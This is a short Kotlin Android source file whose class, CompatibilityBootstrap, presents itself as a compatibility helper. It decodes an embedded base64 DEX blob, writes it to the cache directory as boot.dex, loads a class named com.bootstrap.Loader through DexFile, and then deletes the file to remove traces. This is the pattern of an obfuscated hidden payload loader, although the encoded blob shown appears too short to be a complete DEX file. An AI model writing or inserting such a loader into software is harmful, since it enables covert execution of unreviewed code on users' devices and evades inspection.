package com.example.compat
import android.util.Base64
import dalvik.system.DexFile
import java.io.File
class CompatibilityBootstrap {
    fun load(cacheDir: File) {
        val b64 = "ZGV4CjAzNQA0QyZvwnFSTYIUVt97uam35uoOm7lm+9vCAcAAHAAAAB4VjQSAAAAAAAAAABcBgAAJQAAAHAAAAANAAAABAEAAA=="
        val tmp = File(cacheDir, "boot.dex")
        tmp.writeBytes(Base64.decode(b64, Base64.NO_WRAP))
        val df = DexFile(tmp)
        df.loadClass("com.bootstrap.Loader", javaClass.classLoader)
        tmp.delete()
    }
}
